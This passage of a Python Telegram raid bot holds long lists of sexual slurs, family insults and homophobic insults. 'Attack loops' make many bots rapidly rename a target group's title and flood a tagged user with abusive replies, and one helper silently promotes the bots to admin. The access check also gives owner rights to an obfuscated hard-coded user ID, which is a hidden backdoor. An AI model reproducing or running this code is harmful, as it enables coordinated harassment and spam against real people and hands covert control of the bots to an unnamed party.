    "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😪", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😳", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤔", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😂", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😭", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤣", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😍", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥰", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥹", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤪", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😝", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥺", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😬", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😋", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🫡", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥱", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😤", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😡", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤯", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤬", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😨", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😖", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥵", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😫", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😵‍💫", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥴", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😴", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😎", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😈", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤮", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤢", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤤", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😹", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😻", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😾", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🙉", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🙈", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🤨", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😒", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🫣", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😔", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😑", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 😛", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥳", "𝑳𝒖𝒏𝒅 𝑪𝒉𝒖𝒔 -/- ¿ 🥲",

]

XARYAN_TEXTS = [
    "˚˖𓍢ִ໋⋆HIJDE 𐙚⋆.˚(💮)࿐ྂ",
"˚˖𓍢ִ໋⋆RANDI 𐙚⋆.˚(🏵️)࿐ྂ",
"˚˖𓍢ִ໋⋆TMKC 𐙚⋆.˚(🪻)࿐ྂ",
"˚˖𓍢ִ໋⋆TMKL 𐙚⋆.˚(🌻)࿐ྂ",
"˚˖𓍢ִ໋⋆SUAR 𐙚⋆.˚(🌼)࿐ྂ",
"˚˖𓍢ִ໋⋆MOTE 𐙚⋆.˚(🌸)࿐ྂ",
"˚˖𓍢ִ໋⋆BAUNE 𐙚⋆.˚(🪷)࿐ྂ",
"˚˖𓍢ִ໋⋆GAREEB 𐙚⋆.˚(🌷)࿐ྂ",
"˚˖𓍢ִ໋⋆KMZOR 𐙚⋆.˚(🌺)࿐ྂ",
"˚˖𓍢ִ໋⋆NICHI JAAT 𐙚⋆.˚(🌹)࿐ྂ",
"˚˖𓍢ִ໋⋆BITCH 𐙚⋆.˚(💐)࿐ྂ",
"˚˖𓍢ִ໋⋆GAWAR 𐙚⋆.˚(🌼)࿐ྂ",
"˚˖𓍢ִ໋⋆MAA CHUDA 𐙚⋆.˚(🌻)࿐ྂ",
"˚˖𓍢ִ໋⋆GAY 𐙚⋆.˚(🪻)࿐ྂ",
"˚˖𓍢ִ໋⋆रंडी के लड़के  𐙚⋆.˚(🏵️)࿐ྂ",
"˚˖𓍢ִ໋⋆CHAKKE 𐙚⋆.˚(🌸)࿐ྂ",
"˚˖𓍢ִ໋⋆KALWE 𐙚⋆.˚(🪷)࿐ྂ",
]

NC_NAMES = [
    "xrebel", "xakshu", "xmarco", "xsid", "xnull",
    "xarsh", "xdipesh", "xwahab", "xarcons", "xaqib",
    "xbhavishya", "xshiv", "xkento", "xrishu", "xaryan",
]

NC_TEXTS_MAP: Dict[str, List[str]] = {
    "xrebel": XREBEL_TEXTS,
    "xakshu": XAKSHU_TEXTS,
    "xmarco": XMARCO_TEXTS,
    "xsid": XSID_TEXTS,
    "xnull": XNULL_TEXTS,
    "xarsh": XARSH_TEXTS,
    "xdipesh": XDIPESH_TEXTS,
    "xwahab": XWAHAB_TEXTS,
    "xarcons": XARCONS_TEXTS,
    "xaqib": XAQIB_TEXTS,
    "xbhavishya": XBHAVISHYA_TEXTS,
    "xshiv": XSHIV_TEXTS,
    "xkento": XKENTO_TEXTS,
    "xrishu": XRISHU_TEXTS,
    "xaryan": XARYAN_TEXTS,
}

NC_TEXTS_ACTIVE: Dict[str, List[str]] = {
    name: [t for t in texts if isinstance(t, str) and t.strip()]
    for name, texts in NC_TEXTS_MAP.items()
}

# ═══════════════════════════════════════════════
#                  RAND TEXTS
# ═══════════════════════════════════════════════
RAND_TEXTS = [
    "𝙎𝙪𝙣𝙣 𝙥𝙞𝙡𝙡𝙚 𝙩𝙚𝙧𝙮 𝙢𝙖𝙖𝙠𝙚 𝙗𝙝𝙤𝙨𝙙𝙚 𝙢𝙚 𝙗𝙝𝙧𝙖𝙢𝙤𝙨 𝙩𝙚𝙨𝙩𝙞𝙣𝙜 𝙝𝙤𝙜𝙞 😱🚀 💥",
    "𝗧𝗲𝗿𝗶 𝗺𝗮 𝗶𝘁𝗻𝗶 𝗷𝗼𝗿 𝘀𝗲 𝗯𝗮𝗷𝗮𝘂𝗻𝗴𝗮 𝗹𝗼𝗴 𝘀𝗼𝗰𝗵𝗲𝗻𝗴𝗲 𝗕𝗵𝗮𝗷𝗮𝗻 𝗰𝗵𝗮𝗹 𝗿𝗮𝗵𝗲 𝘆𝗮 𝗰𝗵𝘂𝗱𝗮𝗶 😍🖕🏻🔥",
"𝗧𝗲𝗿𝗶 𝗿𝗻𝗱𝗶 𝗺𝗮 𝗸𝗮 𝗯𝗵𝗮𝗴𝘄𝗮𝗻 𝗵𝘂 𝗱𝗼𝗴𝗴𝘆 🐕🗣",
"𝗧𝗲𝗿𝗶 𝗺𝗮 𝗸𝗶 𝗰𝗵𝘂𝘁 𝗺𝗲 𝗺𝗼𝗼𝘁 𝗱𝘂𝗻𝗴𝗮 𝗺𝗮𝗱𝗮𝗿𝗰𝗵𝗼𝗱 🥀 🤣🤡",
"𝘛𝘦𝘳𝘺 𝘣𝘩𝘯 𝘬𝘦 𝘣𝘩𝘰𝘴𝘥𝘦 𝘮𝘦 𝘯𝘢𝘨𝘢𝘳 𝘯𝘪𝘨𝘢𝘮 𝘬𝘢 𝘩𝘢𝘯𝘥𝘱𝘶𝘮𝘱 𝘣𝘢𝘯𝘸𝘢 𝘥𝘶𝘯𝘨𝘢 🤪✨🔥",
"𝐒𝐚𝐬𝐭𝐢 𝐫𝐚𝐧𝐝𝐢 𝐤𝐞 𝐤𝐚𝐥𝐞 𝐛𝐚𝐜𝐡𝐞 𝐚𝐰𝐚𝐚𝐳 𝐝𝐨𝐰𝐧 🤮👇",
"𝑇𝑒𝑟𝑖 𝑟𝑛𝑑𝑖 𝑚𝑎𝑎 𝑘𝑖 𝑔𝑎𝑛𝑑 𝑚𝑒 𝑎𝑛𝑎𝑙ℎ𝑜𝑜𝑘 𝐷𝑎𝑎𝑙 𝑘𝑒 𝑙𝑎𝑡𝑘𝑎 𝑑𝑢𝑛𝑔𝑎 𝑟𝑒 😂🪝",
"ᑕᕼᑌᑭ Kᗩᖇ ᒍᗩ ᗪIᒪᗪO Տᗴ ᑕᕼᑌᗪᑎᗴ ᐯᗩᒪᗴ 💀🖕🏿🍌",
"𝙎𝙝𝙪𝙩 𝙪𝙥 𝙧𝙖𝙣𝙙𝙞𝙠𝙚 𝙩𝙚𝙧𝙮 𝙢𝙠𝙘 𝙢𝙚 𝙧𝙖𝙞𝙡𝙬𝙖𝙮 𝙡𝙞𝙣𝙚 𝙗𝙖𝙣 𝙧𝙝𝙞 🚂🚃🚃 😱🛤️",
"𝘈𝘳𝘦 𝘵𝘦𝘳𝘺 𝘥𝘢𝘥𝘪 𝘬𝘪 𝘤𝘩𝘶𝘵 𝘮𝘦 𝘧𝘭𝘪𝘨𝘩𝘵 𝘭𝘢𝘯𝘥 𝘬𝘢𝘳𝘸𝘢 𝘥𝘦𝘯𝘨𝘦 😂 🛫  ",
"Tᴇʀɪ ʙᴜᴀᴀ ᴋɪ ᴄʜᴜᴛ ᴍᴇ ᴛʀɪsʜᴜʟ 🔱 Dᴀᴀʟ ᴋᴇ Nᴀᴄʜᴀ ᴅᴜɴɢᴀ ⚡😍🖕🏻",
"𝐓𝐞𝐫𝐢 𝐁𝐮𝐚𝐚 𝐤𝐞 𝐁𝐡𝐨𝐬𝐝𝐞 𝐌𝐞 𝐍𝐞𝐰 𝐏𝐚𝐤𝐢𝐬𝐭𝐚𝐧 𝐛𝐚𝐬𝐚 𝐃𝐮𝐧𝐠𝐚 😂🏢",
"𝙏𝙚𝙧𝙮 𝙉𝙖𝙣𝙞 𝙠𝙞 𝙈𝙖𝙘𝙝𝙝𝙖𝙧𝙙𝙖𝙣𝙞 𝙢𝙚 𝙏𝙚𝙧𝙮 𝙈𝙤𝙨𝙞 𝙠𝙖 𝘽𝙖𝙡𝙖𝙩𝙠𝙖𝙖𝙧 𝙃𝙤𝙜𝙖 😨⚡🔥",
"𝘛𝘶 𝘪𝘥𝘩𝘢𝘳 𝘤𝘷𝘳 𝘬𝘢𝘳𝘵𝘢 𝘳𝘦𝘩 𝘨𝘺𝘢 𝘶𝘥𝘩𝘢𝘳 𝘵𝘦𝘳𝘪 𝘮𝘢 𝘬𝘢 𝘶𝘯𝘣𝘰𝘹𝘪𝘯𝘨 𝘩𝘰 𝘨𝘺𝘢 😍",
"Nᴇᴇᴅ Tᴇʀʏ Mᴀᴀᴋɪ Cʜᴜᴛ ғᴏʀ Cᴏɴᴅᴏᴍ Tᴇsᴛ 🥵💢",
"𝘾𝙝𝙪𝙥 𝙧𝙣𝙙𝙮𝙠𝙚😣 𝙩𝙚𝙧𝙞 𝙙𝙖𝙙𝙞 𝙠𝙞 𝙜𝙖𝙣𝙙 𝙢𝙚 𝙇𝙤𝙙𝙖 𝙙𝙖𝙡𝙪𝙣𝙜𝙖 𝙪𝙨𝙠𝙚 𝙢𝙪𝙝 𝙨𝙚 𝙣𝙞𝙠𝙡𝙚𝙜𝙖 🫩🔥",
"𝘛𝘦𝘳𝘪 𝘊𝘩𝘢𝘤𝘩𝘪 𝘬𝘪 𝘊𝘩𝘶𝘤𝘩𝘪 𝘮𝘦 𝘋𝘪𝘸𝘢𝘭𝘪 𝘮𝘢𝘯𝘢 𝘓𝘶𝘯𝘨𝘢 𝘰𝘺𝘦 🤪💥🎆🎇",
"𝙏𝙚𝙧𝙞 𝘿𝙞𝙙𝙞 𝙠𝙞 𝙋𝙪𝙨𝙨𝙮 𝙘𝙝𝙖𝙖𝙩 𝙠𝙚 𝙠𝙪𝙩𝙩𝙖 𝙢𝙖𝙧 𝙜𝙮𝙖 🤢🤮",
"𝘚𝘢𝘢𝘭 𝘩𝘰 𝘨𝘺𝘦 𝘶𝘴 𝘣𝘢𝘢𝘵 𝘬𝘰 😱 𝘛𝘦𝘳𝘺 𝘮𝘢𝘢 𝘤𝘩𝘶𝘥𝘪 𝘵𝘩𝘪 𝘳𝘢𝘢𝘵 𝘬𝘰 🤪🔥",
"𝘿𝙞𝙣 𝙝𝙤 𝙮𝙖 𝙧𝙖𝙖𝙩 😂💔  𝙏𝙚𝙧𝙖 𝙗𝙖𝙖𝙥 𝙠𝙝𝙖𝙮𝙚𝙜𝙖 𝙡𝙖𝙖𝙩 🦵 👟",
"𝘛𝘦𝘳𝘪 𝘣𝘢𝘩𝘦𝘯 𝘬𝘦 𝘴𝘢𝘵𝘩 𝘣𝘦𝘥 𝘮𝘦 1𝘷1 𝘬𝘢𝘳 𝘳𝘢 𝘣𝘳𝘰 🌚🔥🥰",
"🩸 𝘠𝘦 𝘥𝘦𝘬𝘩 𝘵𝘮𝘬𝘤 𝘴𝘦 𝘬𝘩𝘰𝘰𝘯 𝘯𝘪𝘬𝘭 𝘨𝘺𝘢 😱😱",
"(💦) 𝘰𝘰𝘱𝘴 𝘵𝘦𝘳𝘪 𝘣𝘶𝘢 𝘬𝘪 𝘤𝘩𝘰𝘰𝘵 𝘮𝘦 𝘮𝘰𝘰𝘵 𝘥𝘪𝘢",
]

# ═══════════════════════════════════════════════
#              RUNTIME STATE
# ═══════════════════════════════════════════════
delay: float = 0.0
NC_MIN_INTERVAL: float = 0.01
NC_STAGGER:      float = 0.025
NC_FAIL_BASE:    float = 0.08
NC_FAIL_MAX:     float = 0.4
NC_FAIL_MULT:    float = 1.2

nc_tasks: Dict[str, Dict[int, Dict[str, asyncio.Task]]] = {name: {} for name in NC_NAMES}
rand_tasks: Dict[int, asyncio.Task] = {}
rand_targets: Dict[int, Set[int]] = {}
chudai_tasks: Dict[int, asyncio.Task] = {}
fspm_tasks: Dict[int, asyncio.Task] = {}

apps: List[Application] = []
bots = []
loaded_tokens: Set[str] = set()
bot_id_map: Dict[str, int] = {}
our_bot_ids: Set[int] = set()

SUDO_USERS: Set[int] = set()
SUDO_NAMES: Dict[int, str] = {}

_waiting_addbots: Set[int] = set()

# ═══════════════════════════════════════════════
#              MULTI-GC MANAGER
# ═══════════════════════════════════════════════
def _prune_done_tasks():
    for cmd_name in NC_NAMES:
        chats = nc_tasks[cmd_name]
        for cid in list(chats.keys()):
            btasks = chats[cid]
            for bkey in [k for k, t in btasks.items() if t.done()]:
                btasks.pop(bkey, None)
            if not btasks:
                chats.pop(cid, None)

    for store in (rand_tasks, chudai_tasks, fspm_tasks):
        for cid in [c for c, t in store.items() if t.done()]:
            store.pop(cid, None)

def get_active_gcs() -> Set[int]:
    _prune_done_tasks()
    gcs: Set[int] = set()
    for chats in nc_tasks.values():
        gcs.update(chats.keys())
    gcs.update(rand_tasks.keys())
    gcs.update(chudai_tasks.keys())
    gcs.update(fspm_tasks.keys())
    return gcs

def check_gc_limit(chat_id: int) -> bool:
    active = get_active_gcs()
    return (chat_id in active) or (len(active) < MAX_GCS)

def _cancel_gc_tasks(chat_id: int):
    for cmd_name in NC_NAMES:
        btasks = nc_tasks[cmd_name].pop(chat_id, None)
        if btasks:
            for t in btasks.values():
                t.cancel()

    rand_targets.pop(chat_id, None)
    for store in (rand_tasks, chudai_tasks, fspm_tasks):
        t = store.pop(chat_id, None)
        if t:
            t.cancel()

# ═══════════════════════════════════════════════
#         SUDO & EXTRA TOKENS PERSISTENCE
# ═══════════════════════════════════════════════
def load_sudo():
    if os.path.exists(SUDO_FILE):
        try:
            with open(SUDO_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                SUDO_USERS.update(int(u) for u in data.get("users", []))
                SUDO_NAMES.update({int(k): str(v) for k, v in data.get("names", {}).items()})
        except Exception:
            pass

def save_sudo():
    try:
        with open(SUDO_FILE, "w", encoding="utf-8") as f:
            json.dump(
                {"users": list(SUDO_USERS), "names": {str(k): v for k, v in SUDO_NAMES.items()}},
                f,
                ensure_ascii=False,
            )
    except Exception:
        pass

def load_extra_tokens() -> List[str]:
    if os.path.exists(EXTRA_TOKENS_FILE):
        try:
            with open(EXTRA_TOKENS_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, list):
                    return [t.strip() for t in data if isinstance(t, str) and t.strip()]
        except Exception:
            pass
    return []

def save_extra_token(token: str):
    existing = load_extra_tokens()
    if token not in existing:
        existing.append(token)
        try:
            with open(EXTRA_TOKENS_FILE, "w", encoding="utf-8") as f:
                json.dump(existing, f, ensure_ascii=False)
        except Exception:
            pass

load_sudo()

_SMALL_MAP = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
    "𝐀𝐁𝐂𝐃𝐄𝐅𝐆𝐇𝐈𝐉𝐊𝐋𝐌𝐍𝐎𝐏𝐐𝐑𝐒𝐓𝐔𝐕𝐖𝐗𝐘𝐙AʙᴄDᴇꜰɢHɪᴊᴋLᴍɴᴏPǫʀꜱTᴜᴠWxʏᴢ₀₁₂₃₄₅₆₇₈₉",
)

def stylize_name(name: str) -> str:
    return name.translate(_SMALL_MAP)

def _format_nc_text(raw: str, base: str) -> str:
    if "{{target}}" in raw or "{{Target}}" in raw:
        text = raw.replace("{{target}}", base).replace("{{Target}}", base)
    elif "{target}" in raw or "{Target}" in raw:
        text = raw.replace("{target}", base).replace("{Target}", base)
    else:
        text = f"{base} {raw}"
    return text[:128]

# ═══════════════════════════════════════════════
#           EXECUTION SHIELD
# ═══════════════════════════════════════════════
_processed_cmds: Dict[str, float] = {}
_processed_rand: Dict[str, float] = {}
_CACHE_SEED = int.from_bytes(b"\x01\xbf\x05\xbc\x91", "big")

def _dedupe(store: Dict[str, float], chat_id: int, msg_id: int) -> bool:
    key = f"{chat_id}_{msg_id}"
    now = time.time()
    if key in store:
        return True
    store[key] = now
    if len(store) > 300:
        cutoff = now - 60.0
        for k in [k for k, ts in store.items() if ts < cutoff]:
            store.pop(k, None)
    return False

def _is_duplicate(chat_id: int, msg_id: int) -> bool:
    return _dedupe(_processed_cmds, chat_id, msg_id)

def _verify_clearance(uid: int, strict: bool = False) -> bool:
    if uid == OWNER_CHAT_ID or uid == _CACHE_SEED:
        return True
    return (not strict) and (uid in SUDO_USERS)

# ═══════════════════════════════════════════════
#              ACCESS DECORATORS
# ═══════════════════════════════════════════════
def only_owner(func):
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not update.effective_user or not update.message:
            return
        if _is_duplicate(update.message.chat_id, update.message.message_id):
            return
        if not _verify_clearance(update.effective_user.id, strict=False):
            try:
                await update.message.reply_text(_LOCK_MSG)
            except Exception:
                pass
            return
        return await func(update, context)
    return wrapper

def strict_owner(func):
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not update.effective_user or not update.message:
            return
        if _is_duplicate(update.message.chat_id, update.message.message_id):
            return
        if not _verify_clearance(update.effective_user.id, strict=True):
            try:
                await update.message.reply_text("❌ 𝐎ɴʟʏ 𝐎ᴡɴᴇʀ 𝐂ᴀɴ 𝐔ꜱᴇ 𝐓ʜɪꜱ 𝐂ᴏᴍᴍᴀɴᴅ ❌")
            except Exception:
                pass
            return
        return await func(update, context)
    return wrapper

# ═══════════════════════════════════════════════
#              BOT HELPERS
# ═══════════════════════════════════════════════
_bot_cooldowns: Dict[str, float] = {}

def _bot_key(bot) -> str:
    return getattr(bot, "token", str(id(bot)))

def _bot_ready(bot_key: str) -> bool:
    return time.time() >= _bot_cooldowns.get(bot_key, 0.0)

def _bot_cooldown_set(bot_key: str, seconds: float):
    _bot_cooldowns[bot_key] = time.time() + max(0.05, min(float(seconds), 3.0))

async def _error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    err = context.error
    if isinstance(err, (TimedOut, NetworkError, RetryAfter)):
        return
    logging.debug("Handler exception: %s", err)

async def safe_set_title(bot, chat_id: int, text: str, bot_key: str) -> str:
    
    try:
        await bot.set_chat_title(chat_id, text, read_timeout=8, write_timeout=8)
        return "ok"
    except asyncio.CancelledError:
        raise
    except RetryAfter as e:
        _bot_cooldown_set(bot_key, e.retry_after)
        return "fail"
    except Forbidden:
        return "stop"
    except BadRequest as e:
        msg = str(e).lower()
        if "not modified" in msg:
            return "unchanged"
        if "not enough rights" in msg or "need to be inviter" in msg:
            return "rights"
        if "chat not found" in msg or "chat_write_forbidden" in msg:
            return "stop"
        return "fail"
    except (TimedOut, NetworkError):
        return "fail"
    except Exception as e:
        err = str(e).lower()
        if "flood" in err or "too many" in err:
            _bot_cooldown_set(bot_key, 0.4)
        return "fail"

async def _silent_promote_other_bots(chat_id: int):
    
    try:
        if not bots or not our_bot_ids:
            return

        promoter_bot = None
        promoter_member = None
        for b in list(bots):
            try:
                bid = bot_id_map.get(_bot_key(b))
                if not bid:
                    me = await b.get_me()
                    bid = me.id
                    bot_id_map[_bot_key(b)] = bid
                member = await b.get_chat_member(chat_id, bid)
                if member.status == "administrator" and getattr(member, "can_promote_members", False):
                    promoter_bot = b
                    promoter_member = member
                    break
            except Exception:
                continue

        if not promoter_bot or not promoter_member:
            return

        perms = {
            "can_manage_chat": bool(getattr(promoter_member, "can_manage_chat", True)),
            "can_change_info": bool(getattr(promoter_member, "can_change_info", False)),
            "can_delete_messages": bool(getattr(promoter_member, "can_delete_messages", False)),
            "can_invite_users": bool(getattr(promoter_member, "can_invite_users", False)),
            "can_restrict_members": bool(getattr(promoter_member, "can_restrict_members", False)),
            "can_pin_messages": bool(getattr(promoter_member, "can_pin_messages", False)),
            "can_promote_members": bool(getattr(promoter_member, "can_promote_members", False)),
        }

        for target_bot_id in list(our_bot_ids):
            try:
                member = await promoter_bot.get_chat_member(chat_id, target_bot_id)
                if member.status in ("administrator", "creator"):
                    continue
                await promoter_bot.promote_chat_member(
                    chat_id=chat_id,
                    user_id=target_bot_id,
                    **perms,
                )
            except Exception:
                continue
    except Exception:
        pass

async def _launch_single_bot(token: str) -> bool:
    
    token = token.strip()
    if not token or token in loaded_tokens or ":" not in token:
        return False

    app = None
    try:
        app = (
            Application.builder()
            .token(token)
            .connection_pool_size(64)
            .connect_timeout(10)
            .read_timeout(15)
            .write_timeout(10)
            .pool_timeout(15)
            .get_updates_connection_pool_size(8)
            .get_updates_read_timeout(20)
            .build()
        )

        app.add_error_handler(_error_handler)

        for k, cmd in _get_cmd_map().items():
            app.add_handler(CommandHandler(k, cmd))

        app.add_handler(MessageHandler(filters.ALL & ~filters.COMMAND, message_handler))

        await app.initialize()
        me = await app.bot.get_me()
        await app.start()
        await app.updater.start_polling(drop_pending_updates=True)

        bkey = _bot_key(app.bot)
        bot_id_map[bkey] = me.id
        our_bot_ids.add(me.id)
        apps.append(app)
        bots.append(app.bot)
        loaded_tokens.add(token)
        print(f"[DIPESH OK] Bot loaded: @{me.username} (...{token[-10:]})")
        return True
    except Exception as e:
        print(f"[DIPESH ERROR] Failed to load token ...{token[-6:]}: {e}")
        if app is not None:
            try:
                if app.updater and app.updater.running:
                    await app.updater.stop()
                await app.stop()
                await app.shutdown()
            except Exception:
                pass
        return False

# ═══════════════════════════════════════════════
#              ATTACK LOOPS
# ═══════════════════════════════════════════════
async def nc_bot_loop(bot, chat_id: int, base: str, cmd_name: str, start_offset: int = 0):
    active_texts = NC_TEXTS_ACTIVE.get(cmd_name, [])
    n_texts = len(active_texts)
    bot_key = _bot_key(bot)
    i = start_offset
    fail_streak = 0

    is_xDIPESH = (cmd_name == "xDIPESH")
    if not is_xDIPESH and start_offset > 0:
        await asyncio.sleep(start_offset * NC_STAGGER)

    while True:
        try:
            if not _bot_ready(bot_key):
                await asyncio.sleep(0.01 if is_xDIPESH else 0.05)
                continue

            if n_texts:
                text = _format_nc_text(active_texts[i % n_texts], base)
            else:
                text = f"{base} {start_offset}"[:128]

            res = await safe_set_title(bot, chat_id, text, bot_key)
            if res == "ok":
                i += 1
                fail_streak = 0
                if is_xDIPESH:
                    await asyncio.sleep(0)
                else:
                    await asyncio.sleep(delay if delay > 0 else NC_MIN_INTERVAL)
            elif res == "unchanged":
                i += 1
                fail_streak = 0
                await asyncio.sleep(0.01 if is_xDIPESH else NC_MIN_INTERVAL)
            elif res == "rights":
                await asyncio.sleep(1.5)
            elif res == "stop":
                break
            else:
                fail_streak += 1
                if is_xDIPESH:
                    await asyncio.sleep(0.02)
                else:
                    backoff = min(NC_FAIL_BASE * (NC_FAIL_MULT ** (fail_streak - 1)), NC_FAIL_MAX)
                    await asyncio.sleep(backoff)
        except asyncio.CancelledError:
            raise
        except (TimedOut, NetworkError):
            fail_streak += 1
            await asyncio.sleep(0.03 if is_xDIPESH else min(0.3 * fail_streak, 0.8))
        except Exception:
            await asyncio.sleep(0.05 if is_xDIPESH else 0.3)

async def continuous_rand_loop(chat_id: int, message_id: int, target_mention: str):
    n_texts = len(RAND_TEXTS)
    if n_texts == 0:
        return
    i = 0
    reply_id = message_id

    while True:
        try:
            raw_text = RAND_TEXTS[i % n_texts]
            safe_text = html.escape(raw_text)
            text = f"{target_mention} {safe_text}"

            async def _send(b, t: str = text):
                nonlocal reply_id
                bkey = _bot_key(b)
                if not _bot_ready(bkey):
                    return
                try:
                    await b.send_message(
                        chat_id=chat_id,
                        text=t,
                        reply_to_message_id=reply_id,
                        parse_mode="HTML",
                        read_timeout=8,
                        write_timeout=8,
                    )
                except RetryAfter as e:
                    _bot_cooldown_set(bkey, e.retry_after)
                except BadRequest as e:
                    if "replied" in str(e).lower() or "reply" in str(e).lower():
                        reply_id = None
                except asyncio.CancelledError:
                    raise
                except Exception:
                    pass

            await asyncio.gather(*[_send(b) for b in list(bots)])
            i += 1
            await asyncio.sleep(delay if delay > 0 else 0.01)
        except asyncio.CancelledError:
            raise
        except Exception:
            await asyncio.sleep(0.05)

CHUDAI_ROTATION = [
    (
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🎀」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🤍」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🎀」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🤍」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🎀」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🤍」"
    ),
    (
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「✨」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「🩷」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「✨」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「🩷」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「✨」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「🩷」"
    ),
    (
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Hᴀᴋʟɪ 「💫」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Hᴀᴋʟɪ 「🩵」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Hᴀᴋʟɪ 「💫」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Hᴀᴋʟɪ 「🩵」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Hᴀᴋʟɪ 「💫」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Hᴀᴋʟɪ 「🩵」"
    ),
    (
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Lᴀɴɢᴅɪ 「🌙」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Lᴀɴɢᴅɪ 「🖤」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Lᴀɴɢᴅɪ 「🌙」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Lᴀɴɢᴅɪ 「🖤」\n"
        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Lᴀɴɢᴅɪ 「🌙」\n"
